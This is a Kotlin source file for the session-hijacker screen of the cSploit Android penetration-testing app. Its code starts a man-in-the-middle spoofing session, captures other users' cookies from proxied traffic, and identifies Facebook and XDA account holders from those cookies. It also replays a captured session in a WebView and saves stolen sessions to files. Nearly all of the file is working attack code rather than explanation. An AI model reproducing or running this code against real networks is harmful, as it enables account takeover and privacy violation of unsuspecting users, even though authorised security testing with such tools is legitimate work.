/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.plugins.mitm.hijacker

import android.content.Intent
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.os.AsyncTask
import android.os.Bundle
import android.widget.Toast
import androidx.activity.compose.setContent
import androidx.appcompat.app.AppCompatActivity
import androidx.compose.foundation.ExperimentalFoundationApi
import androidx.compose.foundation.Image
import androidx.compose.foundation.background
import androidx.compose.foundation.combinedClickable
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.items
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.material3.Button
import androidx.compose.material3.CircularProgressIndicator
import androidx.compose.material3.HorizontalDivider
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.Surface
import androidx.compose.material3.Text
import androidx.compose.runtime.LaunchedEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableIntStateOf
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateMapOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.graphics.asImageBitmap
import androidx.compose.ui.layout.ContentScale
import androidx.compose.ui.res.painterResource
import androidx.compose.ui.res.stringResource
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import org.csploit.android.ui.compose.CSploitTheme
import org.csploit.android.ui.compose.ComposeBrandTopBar
import org.csploit.android.ui.compose.ComposeMenuAction
import org.csploit.android.R
import org.csploit.android.core.ChildManager
import org.csploit.android.core.Logger
import org.csploit.android.core.System
import org.csploit.android.gui.dialogs.ConfirmDialog
import org.csploit.android.gui.dialogs.ConfirmDialog.ConfirmDialogListener
import org.csploit.android.gui.dialogs.ErrorDialog
import org.csploit.android.gui.dialogs.InputDialog
import org.csploit.android.gui.dialogs.InputDialog.InputDialogListener
import org.csploit.android.gui.dialogs.SpinnerDialog
import org.csploit.android.gui.dialogs.SpinnerDialog.SpinnerDialogListener
import org.csploit.android.net.http.RequestParser
import org.csploit.android.net.http.proxy.Proxy.OnRequestListener
import org.csploit.android.plugins.mitm.SpoofSession
import org.csploit.android.plugins.mitm.SpoofSession.OnSessionReadyListener
import org.json.JSONObject
import java.io.BufferedInputStream
import java.io.BufferedReader
import java.io.IOException
import java.io.InputStreamReader
import java.net.URL
import java.util.ArrayList
import java.util.HashMap
import java.util.Locale

/**
 * Session hijacker, migrado a Compose puro con
 * [CSploitTheme]: Start/Stop con indicador, aviso inicial y
 * tarjetas de sesión (favicon/foto, usuario o dirección y
 * dominio); toque para secuestrar, toque largo para guardar.
 */
open class Hijacker : AppCompatActivity() {

    private var progressVisible by mutableStateOf(false)
    private var toggleChecked by mutableStateOf(false)
    private var toggleTextRes by mutableIntStateOf(R.string.toggle_button)
    private var mAdapter: SessionListAdapter? = null
    private var mRunning: Boolean = false
    private var mRequestListener: RequestListener? = null
    private var mSpoof: SpoofSession? = null

    open inner class SessionListAdapter {
        private val mSessions = mutableStateMapOf<String, Session>()
        val sessionOrder = mutableStateListOf<String>()
        var tick by mutableIntStateOf(0)

        fun notifyDataSetChanged() {
            tick++
        }

        open inner class FacebookUserTask : AsyncTask<Session, Void, Boolean>() {

            private fun getUserImage(uri: String?): Bitmap? {
                var image: Bitmap? = null
                try {
                    val url = URL(uri)
                    val conn = url.openConnection()
                    conn.connect()

                    val input = conn.getInputStream()
                    val reader = BufferedInputStream(input)

                    image = Bitmap.createScaledBitmap(
                        BitmapFactory.decodeStream(reader), 48, 48, false
                    )

                    reader.close()
                    input.close()
                } catch (e: IOException) {
                    System.errorLogging(e)
                }

                return image
            }

            private fun getUserName(uri: String?): String? {
                var username: String? = null

                try {
                    val url = URL(uri)
                    val conn = url.openConnection()
                    conn.connect()

                    val input = conn.getInputStream()
                    val reader = BufferedReader(
                        InputStreamReader(input)
                    )
                    var line: String?
                    val dataBuilder = StringBuilder()
                    while (true) {
                        line = reader.readLine()
                        if (line == null)
                            break
                        dataBuilder.append(line)
                    }

                    reader.close()
                    input.close()

                    val response = JSONObject(dataBuilder.toString())

                    username = response.getString("name")
                } catch (e: Exception) {
                    System.errorLogging(e)
                }

                return username
            }

            @Deprecated("Deprecated in Java")
            protected override fun doInBackground(
                vararg sessions: Session
            ): Boolean {
                val session = sessions[0]
                val user = session.mCookies!!.get("c_user")

                if (user != null) {
                    val fbUserId = user.getValue()
                    val fbGraphUrl = "https://graph.facebook.com/" +
                        fbUserId + "/"
                    val fbPictureUrl = fbGraphUrl +
                        "picture"

                    session.mUserName = getUserName(fbGraphUrl)
                    session.mPicture = getUserImage(fbPictureUrl)
                }

                return true
            }

            @Deprecated("Deprecated in Java")
            protected override fun onPostExecute(result: Boolean) {
                mAdapter!!.notifyDataSetChanged()
            }
        }

        open inner class XdaUserTask : AsyncTask<Session, Void, Boolean>() {

            private fun getUserImage(uri: String?): Bitmap? {
                var image: Bitmap? = null
                try {
                    val url = URL(uri)
                    val conn = url.openConnection()
                    conn.connect()

                    val input = conn.getInputStream()
                    val reader = BufferedInputStream(input)

                    image = Bitmap.createScaledBitmap(
                        BitmapFactory.decodeStream(reader), 48, 48, false
                    )

                    reader.close()
                    input.close()
                } catch (e: IOException) {
                    System.errorLogging(e)
                }

                return image
            }

            @Deprecated("Deprecated in Java")
            protected override fun doInBackground(
                vararg sessions: Session
            ): Boolean {
                val session = sessions[0]
                val userid = session.mCookies!!.get("bbuserid")
                val username = session.mCookies!!
                    .get("xda_wikiUserName")

                if (userid != null)
                    session.mPicture = getUserImage(
                        "https://media.xda-developers.com/customavatars/avatar"
                            + userid.getValue() + "_1.gif"
                    )

                if (username != null)
                    session.mUserName = username.getValue()
                        .lowercase(Locale.getDefault())

                return true
            }

            @Deprecated("Deprecated in Java")
            protected override fun onPostExecute(result: Boolean) {
                mAdapter!!.notifyDataSetChanged()
            }
        }

        open fun getSession(
            address: String?,
            domain: String?,
            https: Boolean
        ): Session? {
            return mSessions[address + ":" + domain + ":" + https]
        }

        @Synchronized
        open fun addSession(session: Session) {
            val key = session.mAddress + ":" + session.mDomain + ":" +
                session.mHTTPS
            if (!mSessions.containsKey(key))
                sessionOrder.add(key)
            mSessions[key] = session
            tick++
        }

        @Synchronized
        open fun getByPosition(position: Int): Session? {
            return mSessions[sessionOrder[position]]
        }

        open fun getCount(): Int {
            return mSessions.size
        }

        open fun sessionsInOrder(): List<Session> {
            return sessionOrder.mapNotNull { mSessions[it] }
        }

    }

    internal inner class RequestListener : OnRequestListener {

        override fun onRequest(
            https: Boolean, address: String?, hostname: String?,
            headers: ArrayList<String>?
        ) {
            if (headers == null)
                return

            val cookies = RequestParser
                .getCookiesFromHeaders(headers)

            // got any cookie ?
            if (cookies != null && cookies.size > 0) {
                var domain: String? = cookies.get(0).getDomain()

                if (domain == null || domain.isEmpty()) {
                    domain = RequestParser.getBaseDomain(hostname)

                    for (cooky in cookies)
                        cooky.setDomain(domain)
                }

                var session = mAdapter!!.getSession(address, domain, https)

                // new session ^^
                if (session == null) {
                    session = Session()
                    session.mHTTPS = https
                    session.mAddress = address
                    session.mDomain = domain
                    session.mUserAgent = RequestParser.getHeaderValue(
                        "User-Agent", headers
                    )
                }

                // update/initialize session cookies
                for (cookie in cookies) {
                    session.mCookies!!.put(cookie.getName(), cookie)
                }

                val fsession = session
                this@Hijacker.runOnUiThread(object : Runnable {
                    override fun run() {
                        mAdapter!!.addSession(fsession)
                        mAdapter!!.notifyDataSetChanged()
                    }
                })
            }
        }
    }

    public override fun onCreate(savedInstanceState: Bundle?) {
        val themePrefs = getSharedPreferences("THEME", 0)
        val isDark: Boolean = themePrefs.getBoolean("isDark", true)
        if (isDark)
            setTheme(R.style.DarkTheme)
        else
            setTheme(R.style.AppTheme)
        super.onCreate(savedInstanceState)
        setTitle(
            System.getCurrentTarget().toString() + " > MITM > "
                + getString(R.string.session_sniffer)
        )
        mAdapter = SessionListAdapter()
        mSpoof = SpoofSession()

        setContent {
            CSploitTheme(dark = isDark) {
                Surface(
                    modifier = Modifier.fillMaxSize(),
                    color = MaterialTheme.colorScheme.background
                ) {
                    Column(modifier = Modifier.fillMaxSize()) {
                        ComposeBrandTopBar(
                            onBack = { onBackPressed() },
                            actions = { hijackerMenuActions() }
                        )
                        Column(
                            modifier = Modifier
                                .weight(1f)
                                .fillMaxWidth()
                                .padding(16.dp)
                        ) {
                        Row(
                            modifier = Modifier.fillMaxWidth(),
                            verticalAlignment = Alignment.CenterVertically
                        ) {
                            Button(onClick = {
                                toggleChecked = !toggleChecked
                                if (mRunning) {
                                    setStoppedState()
                                } else {
                                    setStartedState()
                                }
                            }) {
                                Text(
                                    if (toggleChecked)
                                        "STOP"
                                    else
                                        stringResource(toggleTextRes)
                                            .uppercase()
                                )
                            }
                            Spacer(modifier = Modifier.weight(1f))
                            if (progressVisible)
                                CircularProgressIndicator()
                        }
                        HorizontalDivider(
                            modifier = Modifier.padding(vertical = 8.dp)
                        )
                        Text(
                            stringResource(R.string.start_hijack),
                            fontSize = 13.sp,
                            color = MaterialTheme.colorScheme
                                .onSurfaceVariant,
                            modifier = Modifier
                                .fillMaxWidth()
                                .padding(8.dp)
                        )
                        val adapter = mAdapter!!
                        @Suppress("UNUSED_EXPRESSION")
                        adapter.tick
                        LazyColumn(
                            modifier = Modifier
                                .weight(1f)
                                .fillMaxWidth()
                                .padding(horizontal = 8.dp)
                        ) {
                            items(adapter.sessionsInOrder()) { session ->
                                SessionRow(session)
                            }
                        }
                        }
                    }
                }
            }
        }
        supportActionBar?.hide()

        mRequestListener = RequestListener()
    }

    @OptIn(ExperimentalFoundationApi::class)
    @androidx.compose.runtime.Composable
    private fun SessionRow(session: Session) {
        LaunchedEffect(session) {
            if (!session.mInited) {
                session.mInited = true
                if (session.mDomain!!.contains("facebook.")
                    && session.mCookies!!.get("c_user") != null
                )
                    mAdapter!!.FacebookUserTask().execute(session)
                else if (session.mDomain!!.contains("xda-developers.")
                    && session.mCookies!!.get("bbuserid") != null
                )
                    mAdapter!!.XdaUserTask().execute(session)
            }
        }
        Row(
            modifier = Modifier
                .fillMaxWidth()
                .padding(bottom = 8.dp)
                .clip(RoundedCornerShape(12.dp))
                .background(MaterialTheme.colorScheme.surfaceVariant)
                .combinedClickable(
                    onClick = { onSessionClick(session) },
                    onLongClick = { onSessionLongClick(session) }
                )
                .padding(14.dp),
            verticalAlignment = Alignment.CenterVertically
        ) {
            Box(
                modifier = Modifier
                    .size(52.dp)
                    .clip(RoundedCornerShape(12.dp))
                    .background(MaterialTheme.colorScheme.surface)
                    .padding(6.dp)
            ) {
                val picture = session.mPicture
                if (picture != null)
                    Image(
                        bitmap = picture.asImageBitmap(),
                        contentDescription =
                            stringResource(R.string.app_name),
                        contentScale = ContentScale.Fit,
                        modifier = Modifier.fillMaxSize()
                    )
                else
                    Image(
                        painter = painterResource(
                            getFaviconFromDomain(session.mDomain!!)
                        ),
                        contentDescription =
                            stringResource(R.string.app_name),
                        contentScale = ContentScale.Fit,
                        modifier = Modifier.fillMaxSize()
                    )
                if (session.mHTTPS)
                    Image(
                        painter = painterResource(
                            R.drawable.https_session
                        ),
                        contentDescription = null,
                        modifier = Modifier
                            .size(18.dp)
                            .align(Alignment.BottomEnd)
                    )
            }
            Column(
                modifier = Modifier
                    .weight(1f)
                    .padding(start = 16.dp)
            ) {
                Text(
                    session.mUserName ?: session.mAddress ?: "",
                    fontSize = 18.sp,
                    color = MaterialTheme.colorScheme.onSurface
                )
                Text(
                    session.mDomain ?: "",
                    fontSize = 14.sp,
                    color = MaterialTheme.colorScheme.onSurfaceVariant
                )
            }
        }
    }

    private fun onSessionClick(session: Session) {
        ConfirmDialog(
            getString(R.string.hijack_session),
            if (mRunning) getString(R.string.start_hijacking)
            else getString(R.string.start_hijacking2),
            this@Hijacker, object : ConfirmDialogListener {
                override fun onConfirm() {
                    if (mRunning)
                        setStoppedState()

                    System.setCustomData(session)

                    startActivity(
                        Intent(
                            this@Hijacker,
                            HijackerWebView::class.java
                        )
                    )
                }

                override fun onCancel() {
                }
            }
        ).show()
    }

    private fun onSessionLongClick(session: Session) {
        InputDialog(
            getString(R.string.save_session),
            getString(R.string.set_session_filename), session
                .getFileName(), true, false, this@Hijacker,
            object : InputDialogListener {
                override fun onInputEntered(name: String) {
                    if (!name.isEmpty()) {
                        try {
                            val filename = session
                                .save(name)

                            Toast.makeText(
                                this@Hijacker,
                                getString(R.string.session_saved_to)
                                    + filename + " .",
                                Toast.LENGTH_SHORT
                            ).show()
                        } catch (e: IOException) {
                            ErrorDialog(
                                getString(R.string.error),
                                e.toString(), this@Hijacker
                            )
                                .show()
                        }
                    } else
                        ErrorDialog(
                            getString(R.string.error),
                            getString(R.string.invalid_session),
                            this@Hijacker
                        ).show()
                }
            }
        ).show()
    }

    private fun setStartedState() {
        if (System.getProxy() != null) {
            System.getProxy()!!.setOnRequestListener(mRequestListener)
        }

        try {
            mSpoof!!.start(object : OnSessionReadyListener {
                override fun onSessionReady() {
                    this@Hijacker.runOnUiThread(object : Runnable {
                        override fun run() {
                            toggleTextRes = R.string.stop
                            progressVisible = true
                            mRunning = true
                        }
                    })
                }

                override fun onError(error: String?, resId: Int) {
                    var error = error
                    error = if (error == null) getString(resId) else error
                    setSpoofErrorState(error)
                }
            })
        } catch (e: ChildManager.ChildNotStartedException) {
            Logger.error(e.message)
            Toast.makeText(
                this@Hijacker, getString(R.string.child_not_started),
                Toast.LENGTH_LONG
            ).show()
        }
    }

    private fun setSpoofErrorState(error: String?) {
        this@Hijacker.runOnUiThread(object : Runnable {
            override fun run() {
                if (!this@Hijacker.isFinishing()) {
                    ErrorDialog(
                        getString(R.string.error), error,
                        this@Hijacker
                    ).show()
                    setStoppedState()
                }
            }
        })
    }

    private fun setStoppedState() {
        mSpoof!!.stop()

        if (System.getProxy() != null)
            System.getProxy()!!.setOnRequestListener(null)

        progressVisible = false

        mRunning = false
        toggleChecked = false
    }

    /** Menú Compose: cargar sesión desde fichero. */
    private fun hijackerMenuActions(): List<ComposeMenuAction> {
        return listOf(
            ComposeMenuAction(
                title = getString(
                    R.string.hijacker_load_from_file
                ),
                iconRes = R.drawable.ic_hex_open,
                onClick = { onLoadMenuAction() }
            )
        )
    }

    private fun onLoadMenuAction() {

            val sessions: ArrayList<String>? = System
                .getAvailableHijackerSessionFiles()

            if (sessions != null && sessions.size > 0) {
                SpinnerDialog(
                    getString(R.string.select_session),
                    getString(R.string.select_session_file),
                    sessions.toTypedArray(),
                    this@Hijacker, object : SpinnerDialogListener {
                        override fun onItemSelected(index: Int) {
                            val filename = sessions.get(index)

                            try {
                                val session: Session? = Session.load(filename)

                                if (session != null) {
                                    mAdapter!!.addSession(session)
                                    mAdapter!!.notifyDataSetChanged()
                                }
                            } catch (e: Exception) {
                                e.printStackTrace()
                                ErrorDialog(
                                    "Error", e.message,
                                    this@Hijacker
                                ).show()
                            }
                        }
                    }
                ).show()
            } else
                ErrorDialog(
                    getString(R.string.error),
                    getString(R.string.no_session_found), this@Hijacker
                )
                    .show()
    }

    @Deprecated("Deprecated in Java")
    override fun onBackPressed() {
        setStoppedState()
        super.onBackPressed()
        overridePendingTransition(R.anim.fadeout, R.anim.fadein)
    }

    companion object {

        private fun getFaviconFromDomain(domain: String): Int {
            if (domain.contains("amazon."))
                return R.drawable.favicon_amazon
            else if (domain.contains("google."))
                return R.drawable.favicon_google
            else if (domain.contains("youtube."))
                return R.drawable.favicon_youtube
            else if (domain.contains("blogger."))
                return R.drawable.favicon_blogger
            else if (domain.contains("tumblr."))
                return R.drawable.favicon_tumblr
            else if (domain.contains("facebook."))
                return R.drawable.favicon_facebook
            else if (domain.contains("twitter."))
                return R.drawable.favicon_twitter
            else if (domain.contains("xda-developers."))
                return R.drawable.favicon_xda
            else
                return R.drawable.favicon_generic
        }
    }
}
